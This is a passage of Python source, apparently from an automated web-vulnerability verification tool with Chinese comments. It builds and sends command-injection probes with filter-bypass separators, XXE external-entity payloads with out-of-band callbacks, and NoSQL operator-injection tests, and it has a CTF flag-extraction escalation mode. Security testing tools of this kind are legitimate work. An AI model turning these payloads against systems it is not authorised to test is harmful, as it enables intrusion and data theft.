        return [("multipart", f) for f in fields[:2]]
    param_cands = list(dict.fromkeys([
        *contracts.sanitize_param_names(task.get("focus_params") or () if isinstance(task, dict) else ()),
        *contracts.sanitize_param_names(rc.get("body_params") or ()),
        *contracts.sanitize_param_names(task.get("need_params") or () if isinstance(task, dict) else ()),
        "xml",
    ]))[:2]
    if rc.get("json_like") is True or "json" in ct:
        return [*[("json", p) for p in param_cands], ("xml", None)][:3]
    if "form" in ct or "urlencoded" in ct:
        return [*[("form", p) for p in param_cands], ("xml", None)][:3]
    return [("xml", None), ("json", param_cands[0])]


def _send_xxe_probe(task: dict, runtime: dict, xml: str, transport: str, field, *, source: str, phase: str):
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "POST").upper()
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    rundir = runtime.get("rundir")
    if method in ("GET", "HEAD", "OPTIONS"):
        q_cands, _b = _candidate_params(task, "xxe", rundir)
        param = (q_cands or ["xml"])[0]
        return _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value=xml, source=source, phase=phase,
        )
    if transport == "multipart" and field:
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
        file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
        body_params = contracts.sanitize_param_names(rc.get("body_params") or ())
        form_data = {}
        for p in body_params:
            if p == field or p in file_fields:
                continue
            form_data[p] = _sibling_default_value(p, form_defaults)
        files = {field: ("payload.xml", xml.encode("utf-8"), "application/xml")}
        audit_body = "multipart field=%s filename=payload.xml\n%s" % (field, xml)
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint,
            data=(form_data or None), headers={}, files=files,
            audit_body=audit_body, source=source, phase=phase,
        )
    if transport == "json" and field:
        json_raw = json.dumps({field: xml}, ensure_ascii=False)
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint,
            data=json_raw.encode("utf-8"),
            headers={"Content-Type": "application/json"},
            audit_body=json_raw, source=source, phase=phase,
        )
    if transport == "form" and field:
        form_raw = urllib.parse.urlencode({field: xml})
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint,
            data=form_raw.encode("utf-8"),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            audit_body=form_raw, source=source, phase=phase,
        )
    return _send_raw_probe(
        req_fn, audit_fn, rundir, task,
        method=method, endpoint=endpoint,
        data=xml, headers={"Content-Type": "application/xml"},
        audit_body=xml, source=source, phase=phase,
    )


def _cmdi_filter_hint(probe: dict) -> bool:
    st = (probe or {}).get("status")
    if isinstance(st, int) and st in (403, 406, 429):
        return True
    return bool(_CMDI_FILTER_HINT_RE.search(str((probe or {}).get("body") or "")))


def _verify_cmdi(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    q_cands, b_cands = _candidate_params(task, "cmdi", rundir)
    params = list(q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands)
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    prev_cv = _load_confirmed_vector(task, rundir, expected_attack="cmdi")
    confirmed_p = str(task.get("_confirmed_param") or prev_cv.get("param") or "").strip()
    if confirmed_p:
        if confirmed_p in params:
            params.remove(confirmed_p)
        params.insert(0, confirmed_p)
        if skip_safe:
            params = [confirmed_p]
    last_reason = "no_cmdi_echo"
    best_safe_finding = None

    for param in params[:4]:
        base = _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value="parallax_cmdi_safe", source="deep_verify:cmdi", phase="baseline",
        )
        if base is None:
            continue
        saw_filter_hint = _cmdi_filter_hint(base)
        working_sep = (
            task.get("_confirmed_sep")
            if isinstance(task.get("_confirmed_sep"), str) and task.get("_confirmed_sep")
            else prev_cv.get("separator")
        )
        working_space = prev_cv.get("space_bypass") if isinstance(prev_cv.get("space_bypass"), str) else None
        for sep, cmd in (() if skip_safe else _CMDI_SAFE_TEMPLATES):
            payload = sep + cmd
            inj = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=payload, source="deep_verify:cmdi", phase="safe_probe",
            )
            if inj is None:
                continue
            if _cmdi_filter_hint(inj):
                saw_filter_hint = True
            finding, reason = _assess_and_commit(
                task, runtime, attack="cmdi", assert_kind="cmdi", mode=mode,
                endpoint=endpoint, method=method, probe=inj,
                probes_for_attempts=(base, inj),
                ev_refs=[inj["ref"], base["ref"]],
                differential={
                    "marker": _CMDI_MARKER,
                    "raw_input": f"{inj['url']} {payload}",
                    "baseline": {"status": base["status"], "body": base["body"]},
                    "injected": {"status": inj["status"], "body": inj["body"]},
                    "control": {"status": base["status"], "body": base["body"]},
                },
                title=f"命令注入深度验证确认：{endpoint} 参数 {param}",
                source_tag="cmdi", param=param, attempts_out=attempts_out,
            )
            last_reason = reason or last_reason
            if finding is not None:
                working_sep = sep
                working_space = "${IFS}" if "${IFS}" in cmd else ("$IFS$9" if "$IFS$9" in cmd else " ")
                _record_confirmed_vector(rundir, task, {
                    "attack": "cmdi",
                    "param": str(param),
                    "separator": sep,
                    "space_bypass": working_space,
                    "payload_sample": payload,
                    "source_ref": str(inj.get("ref") or ""),
                })
                if _is_goal_satisfied(finding, mode):
                    return finding
                best_safe_finding = best_safe_finding or finding
                break

        if mode == "ctf_extract" and (best_safe_finding is not None or saw_filter_hint or skip_safe):
            best_safe_finding, satisfied = ctf_extract.cmdi_ctf_extract(
                task, runtime, mode,
                endpoint=endpoint, method=method, param=param,
                working_sep=working_sep, working_space=working_space,
                best_safe_finding=best_safe_finding, attempts_out=attempts_out,
                send_probe_fn=_send_probe,
                cmdi_filter_hint_fn=_cmdi_filter_hint,
                update_wm_clues_fn=_update_wm_clues,
                assess_and_commit_fn=_assess_and_commit,
                is_goal_satisfied_fn=_is_goal_satisfied,
            )
            if satisfied:
                return best_safe_finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="cmdi", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


_XML_TAG_NAME_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_.-]{0,48}$")


def _xxe_payload(
    target: str,
    *,
    root_tag: str = "root",
    body_template: str = "<root>{entity_ref}</root>",
) -> str:
    safe_target = str(target or "").replace('"', "%22")
    rtag = root_tag if _XML_TAG_NAME_RE.fullmatch(str(root_tag or "")) else "root"
    tmpl = body_template if (isinstance(body_template, str) and "{entity_ref}" in body_template) else f"<{rtag}>{{entity_ref}}</{rtag}>"
    body_xml = tmpl.replace("{entity_ref}", "&xxe;")
    return (
        f'<?xml version="1.0"?><!DOCTYPE {rtag} ['
        f'<!ENTITY xxe SYSTEM "{safe_target}">'
        f']>{body_xml}'
    )


def _collect_xxe_candidate_skels(rundir: str | None, endpoint: str) -> list[tuple[str, str]]:
    default_skel = ("root", "<root>{entity_ref}</root>")
    if not rundir or not endpoint or not state.site_blackboard_enabled():
        return [default_skel]
    out: list[tuple[str, str]] = []
    seen: set[tuple[str, str]] = set()
    try:
        bb = state.get_origin_blackboard(rundir, endpoint)
        if not (isinstance(bb, dict) and bb.get("xml_skeletons")):
            bb = state.harvest_rundir_to_blackboard(rundir, endpoint)
        for item in (bb.get("xml_skeletons") or ()) if isinstance(bb, dict) else ():
            if not isinstance(item, dict):
                continue
            rtag = str(item.get("root") or "").strip()
            if not _XML_TAG_NAME_RE.fullmatch(rtag):
                continue
            for tmpl in (item.get("templates") or ()):
                if not isinstance(tmpl, str) or "{entity_ref}" not in tmpl:
                    continue
                pair = (rtag, tmpl)
                if pair not in seen:
                    seen.add(pair)
                    out.append(pair)
                    if len(out) >= 4:
                        break
            if len(out) >= 4:
                break
    except Exception:                                             # noqa: BLE001
        pass
    if default_skel not in seen:
        out.append(default_skel)
    return out


def _verify_xxe(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "POST").upper()
    rundir = runtime.get("rundir")
    listener = runtime.get("oob_listener")
    transports = _xxe_transports(task)
    last_reason = "no_xxe_parse"
    best_safe_finding = None
    candidate_skels = _collect_xxe_candidate_skels(rundir, endpoint)
    matched_skel: tuple[str, str] | None = None

    if listener is not None:
        cb_host, cb_port = listener.endpoint_info()
        if (cb_host and cb_port) or (hasattr(listener, "is_available") and listener.is_available()):
            tok_meta = listener.issue_token(str(task["task_id"]), kind="xxe")
            cb_url = tok_meta["callback_url"]
            _safe_update_wm(
                rundir, task,
                {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": False, "hit_count": 0}]},
            )
            oob_hit = False
            cb_cands_x = [cb_url]
            if (
                os.environ.get("FX_OOB_CONTAINER_BRIDGE", "1").strip() != "0"
                and (urllib.parse.urlsplit(endpoint).hostname or "").lower() in ("127.0.0.1", "localhost", "::1")
                and isinstance(tok_meta.get("alt_callback_urls"), list)
                and tok_meta["alt_callback_urls"]
            ):
                cb_cands_x.append(tok_meta["alt_callback_urls"][0])
            for r0, t0 in candidate_skels[:3]:
                for _cb_x in cb_cands_x[:2]:
                    xml = _xxe_payload(_cb_x, root_tag=r0, body_template=t0)
                    for transport, field in transports:
                        probe = _send_xxe_probe(
                            task, runtime, xml, transport, field, source="deep_verify:xxe", phase="oob_probe",
                        )
                        if probe is None:
                            continue
                        if hasattr(listener, "record_probe_context"):
                            listener.record_probe_context(tok_meta["token"], {
                                "task_id": str(task["task_id"]),
                                "attack": "xxe",
                                "endpoint": endpoint,
                                "method": method,
                                "param": field or "",
                                "probe_ref": probe.get("ref") or "",
                                "request": dict(probe.get("req_args") or {"method": method, "url": endpoint}),
                                "source": "deep_verify:xxe_oob",
                            })
                        hits = listener.poll_hits(tok_meta["token"], task_id=str(task["task_id"]), wait_sec=0.5)
                        if not hits:
                            continue
                        oob_ref = str(hits[0].get("evidence_ref") or "").strip()
                        if not oob_ref:
                            continue
                        if hasattr(listener, "mark_token_claimed"):
                            listener.mark_token_claimed(tok_meta["token"])
                        matched_skel = (r0, t0)
                        _safe_update_wm(
                            rundir, task,
                            {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": True, "hit_count": len(hits)}]},
                        )
                        oob_obs = {
                            "hit": True,
                            "hit_count": len(hits),
                            "token": tok_meta["token"],
                            "task_id": str(task["task_id"]),
                            "evidence_ref": oob_ref,
                        }
                        rh_json = json.dumps(
                            {"status": probe["status"], "content_type": probe["content_type"]},
                            ensure_ascii=False,
                        )
                        finding, reason = _assess_and_commit(
                            task, runtime, attack="xxe", assert_kind="ssrf", mode=mode,
                            endpoint=endpoint, method=method, probe=probe,
                            ev_refs=[oob_ref, probe["ref"]],
                            extra_ctx={"oob_observation": oob_obs}, resp_headers_json=rh_json,
                            title=f"XXE 带外实体回调确认：{endpoint}",
                            source_tag="xxe_oob", attempts_out=attempts_out,
                        )
                        last_reason = reason or last_reason
                        if finding is not None:
                            if _is_goal_satisfied(finding, mode):
                                return finding
                            best_safe_finding = best_safe_finding or finding
                        oob_hit = True
                        break
                    if oob_hit:
                        break
                if oob_hit:
                    break

    for skel_rtag, skel_tmpl in candidate_skels[:5]:
        internal_body = skel_tmpl.replace("{entity_ref}", "&parallax;")
        internal_xml = (
            f'<?xml version="1.0"?><!DOCTYPE {skel_rtag} ['
            f'<!ENTITY parallax "{_XXE_INTERNAL_MARKER}">'
            f']>{internal_body}'
        )
        hit_internal = False
        for transport, field in transports:
            probe = _send_xxe_probe(
                task, runtime, internal_xml, transport, field,
                source="deep_verify:xxe", phase="internal_entity",
            )
            if probe is None:
                continue
            body = str(probe.get("body") or "")
            st = probe.get("status")
            if isinstance(st, int) and not (200 <= st < 300):
                continue
            if _XXE_INTERNAL_MARKER in body and "<!ENTITY" not in body and "<!DOCTYPE" not in body:
                matched_skel = (skel_rtag, skel_tmpl)
                finding, reason = _assess_and_commit(
                    task, runtime, attack="xxe", assert_kind="xxe", mode=mode,
                    endpoint=endpoint, method=method, probe=probe,
                    extra_ctx={"xxe_internal_entity": {"marker": _XXE_INTERNAL_MARKER}},
                    title=f"XXE 无害内部实体展开确认：{endpoint}",
                    source_tag="xxe_internal", attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                hit_internal = True
                break
        if hit_internal:
            break

    if mode == "ctf_extract":
        extract_skels = [matched_skel] if matched_skel is not None else candidate_skels[:4]
        best_safe_finding, last_reason, satisfied = ctf_extract.xxe_ctf_extract(
            task, runtime, mode,
            endpoint=endpoint, method=method,
            transports=transports, extract_skels=extract_skels,
            best_safe_finding=best_safe_finding, last_reason=last_reason,
            attempts_out=attempts_out,
            xxe_payload_fn=_xxe_payload,
            send_xxe_probe_fn=_send_xxe_probe,
            decode_b64_fn=_decode_b64_printable_chunks,
            update_wm_clues_fn=_update_wm_clues,
            assess_and_commit_fn=_assess_and_commit,
            is_goal_satisfied_fn=_is_goal_satisfied,
        )
        if satisfied:
            return best_safe_finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="xxe", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


_NOSQL_ERR_RE = re.compile(
    r"(?:unknown\s+operator|bad\s+value|invalid\s+operator|\$parallaxInvalidOp|"
    r"cast\s+to\s+string\s+failed|mongoerror|mongodb|mongoose|bson|cannot\s+use\s+operator)",
    re.I,
)


def _extract_json_items_list(body_text: str) -> tuple[list | None, str]:
    """容错提取 JSON 列表或常见包裹容器内的数组，并返回首个可做 $regex 前缀验证的字符串值。"""
    try:
        doc = json.loads(str(body_text or ""))
    except (ValueError, TypeError):
        return None, ""
    items = None
    if isinstance(doc, list):
        items = doc
    elif isinstance(doc, dict):
        for k in ("data", "items", "results", "records", "users", "products", "docs", "rows", "list"):
            v = doc.get(k)
            if isinstance(v, list):
                items = v
                break
        if items is None and isinstance(doc.get("data"), dict):
            for _gk, gv in doc["data"].items():
                if isinstance(gv, list):
                    items = gv
                    break
    sample_val = ""
    if isinstance(items, list):
        for row in items[:3]:
            if isinstance(row, dict):
                for sk, sv in row.items():
                    if isinstance(sv, str) and len(sv.strip()) >= 2 and sk.lower() not in ("id", "_id", "password"):
                        sample_val = sv.strip()
                        break
            if sample_val:
                break
    return items, sample_val


def _is_soft_auth_fail_body(body_text: str) -> bool:
    txt = str(body_text or "").strip()
    if not txt:
        return True
    try:
        doc = json.loads(txt)
    except (ValueError, TypeError):
        return bool(re.search(r"invalid\s+(?:credentials|password|user|token)", txt, re.I))
    if isinstance(doc, dict):
        if doc.get("ok") is False or doc.get("success") is False or doc.get("authenticated") is False:
            return True
        if doc.get("error") and doc.get("error") is not False:
            return True
    return False


def _verify_nosql_operator_diff(task, runtime, mode="safe_proof", *, attempts_out=None):
    """D08: JSON/NoSQL 运算符三向对照 + 强制正交第二验证（淘汰忽略未知 dict 假阳性，严禁 $where）。"""
    if not nosql_verify_enabled():
        return None
    if mode is None:
        mode = resolve_verify_mode(runtime.get("profile"))
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    rundir = runtime.get("rundir")
    nonce = hashlib.sha1(endpoint.encode("utf-8")).hexdigest()[:8]
    imp_val = f"parallax_impossible_{nonce}"

    def _safe_send(m: str, u: str, *, json_body=None):
        try:
            if json_body is not None:
                return req_fn(m, u, json=json_body, timeout=10, verify=False)
            return req_fn(m, u, timeout=10, verify=False)
        except Exception:                                         # noqa: BLE001
            return None

    # 1. JSON body_skeleton 路径（优先）
    skel = rc.get("body_skeleton")
    if method in ("POST", "PUT", "PATCH") and isinstance(skel, dict) and skel:
        leaf_ptrs = contracts.extract_leaf_pointers(skel)
        # D09: GraphQL 载荷严禁把 dict 运算符注入 /query，仅允许变异 /variables/... 叶子节点
        if isinstance(skel.get("query"), str) and isinstance(skel.get("variables"), dict):
            leaf_ptrs = [
                lp for lp in (leaf_ptrs or ())
                if isinstance(lp[0] if isinstance(lp, tuple) else lp, str)
                and (lp[0] if isinstance(lp, tuple) else lp).startswith("/variables/")
            ]
        for _leaf_item in (leaf_ptrs or ())[:6]:
            ptr = _leaf_item[0] if isinstance(_leaf_item, tuple) else _leaf_item
            if not isinstance(ptr, str) or not ptr:
                continue
            param_name = ptr.strip("/").replace("/", ".") or "field"
            try:
                _mt = contracts.mutate_body_skeleton(skel, ptr, {"$ne": imp_val})
                _mf = contracts.mutate_body_skeleton(skel, ptr, {"$eq": imp_val})
                _mi = contracts.mutate_body_skeleton(skel, ptr, {"$parallaxInvalidOp": 1})
                b_true = _mt[0] if isinstance(_mt, tuple) else _mt
                b_false = _mf[0] if isinstance(_mf, tuple) else _mf
                b_invalid = _mi[0] if isinstance(_mi, tuple) else _mi
            except Exception:                                     # noqa: BLE001
                continue
            if not isinstance(b_true, dict) or not isinstance(b_false, dict) or not isinstance(b_invalid, dict):
                continue
            r_true = _safe_send(method, endpoint, json_body=b_true)
            r_false = _safe_send(method, endpoint, json_body=b_false)
            if r_true is None or r_false is None:
                continue
            t_st, f_st = getattr(r_true, "status_code", None), getattr(r_false, "status_code", None)
            t_txt, f_txt = getattr(r_true, "text", "") or "", getattr(r_false, "text", "") or ""
            if not (isinstance(t_st, int) and 200 <= t_st < 300) or _is_soft_auth_fail_body(t_txt):
                continue

            diff_mode = ""
            if isinstance(f_st, int) and f_st in (401, 403):
                diff_mode = "auth_flip"
            elif isinstance(f_st, int) and 200 <= f_st < 300 and _is_soft_auth_fail_body(f_txt):
                diff_mode = "auth_flip"
            else:
                t_items, _sample = _extract_json_items_list(t_txt)
                f_items, _ = _extract_json_items_list(f_txt)
                if isinstance(t_items, list) and isinstance(f_items, list) and len(t_items) > len(f_items) and len(f_items) == 0:
                    diff_mode = "cardinality_flip"
            if not diff_mode:
                continue

            # 正交第二验证 A：非法运算符 $parallaxInvalidOp 对照（若仍返回相同 200 非空列表/认证成功，判后端忽略未知 dict 假阳性！）
            ortho_ok = False
            ortho_kind = ""
            r_inv = _safe_send(method, endpoint, json_body=b_invalid)
            if r_inv is not None:
                i_st = getattr(r_inv, "status_code", None)
                i_txt = getattr(r_inv, "text", "") or ""
                if isinstance(i_st, int) and (i_st in (400, 401, 403, 422, 500) or _NOSQL_ERR_RE.search(i_txt)):
                    ortho_ok = True
                    ortho_kind = "invalid_op_rejected"
                elif diff_mode == "cardinality_flip":
                    i_items, _ = _extract_json_items_list(i_txt)
                    if isinstance(i_items, list) and len(i_items) == 0:
                        ortho_ok = True
                        ortho_kind = "invalid_op_empty"
                elif diff_mode == "auth_flip" and _is_soft_auth_fail_body(i_txt):
                    ortho_ok = True
                    ortho_kind = "invalid_op_rejected"

            # 正交第二验证 B：若 A 未确证，尝试 $regex 前缀正反翻转
            if not ortho_ok:
                t_items, sample_s = _extract_json_items_list(t_txt)
                if sample_s:
                    pfx = re.escape(sample_s[0])
                    try:
                        _mro = contracts.mutate_body_skeleton(skel, ptr, {"$regex": f"^{pfx}"})
                        _mrn = contracts.mutate_body_skeleton(skel, ptr, {"$regex": f"^{imp_val}"})
                        b_rx_ok = _mro[0] if isinstance(_mro, tuple) else _mro
                        b_rx_no = _mrn[0] if isinstance(_mrn, tuple) else _mrn
                    except Exception:                             # noqa: BLE001
                        b_rx_ok = b_rx_no = None
                    if b_rx_ok is not None and b_rx_no is not None:
                        ro = _safe_send(method, endpoint, json_body=b_rx_ok)
                        rn = _safe_send(method, endpoint, json_body=b_rx_no)
                        if ro is not None and rn is not None:
                            o_items, _ = _extract_json_items_list(getattr(ro, "text", "") or "")
                            n_items, _ = _extract_json_items_list(getattr(rn, "text", "") or "")
                            if (
                                getattr(ro, "status_code", None) == 200
                                and isinstance(o_items, list) and len(o_items) > 0
                                and isinstance(n_items, list) and len(n_items) == 0
                            ):
                                ortho_ok = True
                                ortho_kind = "regex_prefix_flip"

            if not ortho_ok:
                continue

            ev_ref, ln, lp = audit_fn(
                rundir, method=method, url=endpoint, status=t_st, body=t_txt[:600],
                source="deep_verify:nosql", extra={"param": param_name, "diff_mode": diff_mode, "ortho": ortho_kind},
            )
            ctx = {
                "type_confusion_probe": {
                    "probe_kind": "nosql_operator_diff",
                    "param": param_name,
                    "true_operator": "$ne",
                    "true_status": t_st,
                    "false_status": f_st,
                    "diff_mode": diff_mode,
                    "orthogonal_verified": True,
                    "orthogonal_kind": ortho_kind,
                },
            }
            verdict = evidence_assert.assess_evidence(
                "type_confusion", t_txt, json.dumps({"param": param_name, "body": b_true}, ensure_ascii=False),
                t_st, "", context=ctx,
            )
            if verdict.get("tier") == evidence_assert.TIER_T3 and verdict.get("passed") is True:
                att = mk_att(task, method, endpoint, b_true, t_st, t_txt, True, str(verdict.get("reason") or ""), source="deep_verify:nosql")
                att["assert_tier"] = "T3"
                att["assert_passed"] = True
                att["assert_supported"] = True
                att["assert_reason"] = str(verdict.get("reason") or "")
                attach_att(att, ev_ref=ev_ref, ev_refs=[ev_ref] if ev_ref else [], log_path=lp, audit_line=ln)
                fnd = l2_primitives._commit_confirmed_finding(
                    task, [att], attempts_out, attack="type_confusion", endpoint=endpoint, method=method,
                    title=f"JSON/NoSQL 运算符注入（{param_name}）：{endpoint}",
                    model_evidence=t_txt, request={"method": method, "url": endpoint, "body": b_true},
                    response_short=t_txt, evidence_ref=ev_ref, evidence_refs=[ev_ref] if ev_ref else [],
                    source="deep_verify:nosql", reason=str(verdict.get("reason") or ""), verdict=verdict,
                )
                if fnd is not None:
                    return fnd

    # 2. URL 查询参数下标语法路径：field[$ne]=... / field[$eq]=...
    if method in ("GET", "HEAD"):
        sp = urllib.parse.urlsplit(endpoint)
        q_pairs = urllib.parse.parse_qsl(sp.query, keep_blank_values=True)
        for idx, (qk, _qv) in enumerate(q_pairs[:6]):
            if not qk or "[" in qk:
                continue

            def _build_q(op: str, val) -> str:
                np = []
                for j, (ok, ov) in enumerate(q_pairs):
                    if j == idx:
                        np.append((f"{ok}[{op}]", str(val)))
                    else:
                        np.append((ok, ov))
                return urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(np), ""))

            u_true = _build_q("$ne", imp_val)
            u_false = _build_q("$eq", imp_val)
            u_inv = _build_q("$parallaxInvalidOp", 1)
            r_true = _safe_send(method, u_true)
            r_false = _safe_send(method, u_false)
            if r_true is None or r_false is None:
                continue
            t_st, f_st = getattr(r_true, "status_code", None), getattr(r_false, "status_code", None)
            t_txt, f_txt = getattr(r_true, "text", "") or "", getattr(r_false, "text", "") or ""
            if not (isinstance(t_st, int) and 200 <= t_st < 300) or _is_soft_auth_fail_body(t_txt):
                continue
            t_items, _ = _extract_json_items_list(t_txt)
            f_items, _ = _extract_json_items_list(f_txt)
            if not (isinstance(t_items, list) and isinstance(f_items, list) and len(t_items) > 0 and len(f_items) == 0):
                continue
            r_inv = _safe_send(method, u_inv)
            if r_inv is None:
                continue
            i_st = getattr(r_inv, "status_code", None)
            i_txt = getattr(r_inv, "text", "") or ""
            i_items, _ = _extract_json_items_list(i_txt)
            ortho_ok = bool(
                (isinstance(i_st, int) and i_st in (400, 422, 500))
                or _NOSQL_ERR_RE.search(i_txt)
                or (isinstance(i_items, list) and len(i_items) == 0)
            )
            if not ortho_ok:
                continue
            ev_ref, ln, lp = audit_fn(
                rundir, method=method, url=u_true, status=t_st, body=t_txt[:600],
                source="deep_verify:nosql_query", extra={"param": qk},
            )
            ctx = {
                "type_confusion_probe": {
                    "probe_kind": "nosql_operator_diff",
                    "param": qk,
                    "true_operator": "$ne",
                    "true_status": t_st,
                    "false_status": f_st,
                    "diff_mode": "cardinality_flip",
                    "orthogonal_verified": True,
                    "orthogonal_kind": "invalid_op_rejected",
                },
            }
            verdict = evidence_assert.assess_evidence(
                "type_confusion", t_txt, json.dumps({"url": u_true, "param": qk}, ensure_ascii=False),
                t_st, "", context=ctx,
            )
            if verdict.get("tier") == evidence_assert.TIER_T3 and verdict.get("passed") is True:
                att = mk_att(task, method, u_true, None, t_st, t_txt, True, str(verdict.get("reason") or ""), source="deep_verify:nosql_query")
                att["assert_tier"] = "T3"
                att["assert_passed"] = True
                att["assert_supported"] = True
                att["assert_reason"] = str(verdict.get("reason") or "")
                attach_att(att, ev_ref=ev_ref, ev_refs=[ev_ref] if ev_ref else [], log_path=lp, audit_line=ln)
                fnd = l2_primitives._commit_confirmed_finding(
                    task, [att], attempts_out, attack="type_confusion", endpoint=endpoint, method=method,
                    title=f"NoSQL 查询参数运算符注入（{qk}）：{endpoint}",
                    model_evidence=t_txt, request={"method": method, "url": u_true, "body": None},
                    response_short=t_txt, evidence_ref=ev_ref, evidence_refs=[ev_ref] if ev_ref else [],
                    source="deep_verify:nosql_query", reason=str(verdict.get("reason") or ""), verdict=verdict,
                )
                if fnd is not None:
                    return fnd
    return None


_DEEP_HANDLERS = {
    "sqli": _verify_sqli,
    "ssti": _verify_ssti,
    "lfi": _verify_lfi,
    "path_traversal": _verify_lfi,
    "ssrf": _verify_ssrf,
    "cmdi": _verify_cmdi,
    "xxe": _verify_xxe,
    "type_confusion": _verify_nosql_operator_diff,
}


def run_deep_verify(
    task: dict,
    attempts: list[dict],
    runtime: dict,
    *,
    attempts_out: list[dict] | None = None,
) -> dict | None:
    """按 task['attack'] 与 resolve_verify_mode(runtime.get('profile')) 分发深层验证子流程。"""
    if not deep_verify_enabled():
        return None
    if not isinstance(task, dict) or not isinstance(runtime, dict):
        return None
    attack = str(task.get("attack") or "").strip().lower()
    if attack in authz_queue.A_TIER_ATTACKS:
        return None
    if not task.get("task_id") or not task.get("endpoint"):
        return None
    for req_key in ("request_fn", "audit_fn", "harness_attempt_fn", "attach_audit_fn"):
        if not callable(runtime.get(req_key)):
            return None

    mode = resolve_verify_mode(runtime.get("profile"))
    rundir = runtime.get("rundir")
    allowed, gate_reason = write_probe_allowed(task, mode, allow_probe=runtime.get("allow_state_probe"))
    if not allowed:
        _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="blocked", reason=gate_reason)
        return None

    handler = _DEEP_HANDLERS.get(attack)
    if handler is None:
        return None

    esc_round = 0
    try:
        esc_round = int(task.get("escalation_round") or 0)
    except (TypeError, ValueError):
        esc_round = 0
    if (
        mode == "ctf_extract"
        and rundir
        and esc_round >= 1
    ):
        rid = state.root_task_id_of(task)
        if rid:
            try:
                wm_prev = state.get_task_working_memory(rundir, rid)
            except Exception:                                     # noqa: BLE001
                wm_prev = None
            if isinstance(wm_prev, dict):
                cur_sig = _wm_clues_signature(rundir, task)
                hist = wm_prev.get("deep_verify_history")
                if isinstance(hist, list) and any(
                    isinstance(h, dict)
                    and h.get("kind") == attack
                    and h.get("mode") == "ctf_extract"
                    and h.get("clues_sig") == cur_sig
                    and h.get("outcome") in ("confirmed", "not_confirmed")
                    for h in hist
                ):
                    return None

    try:
        res = handler(task, runtime, mode, attempts_out=attempts_out)
        if res is not None and mode == "ctf_extract" and not res.get("ctf_flag_matched"):
            _record_dv_history(
                rundir, task, kind=attack, mode=mode,
                outcome="not_confirmed", reason="safe_t3_without_flag",
            )
        return res
    except Exception as exc:                                      # noqa: BLE001
        _record_dv_history(
            rundir, task, kind=attack, mode=mode, outcome="error",
            reason=f"{type(exc).__name__}:{auth.redact(str(exc))[:120]}",
        )
        return None
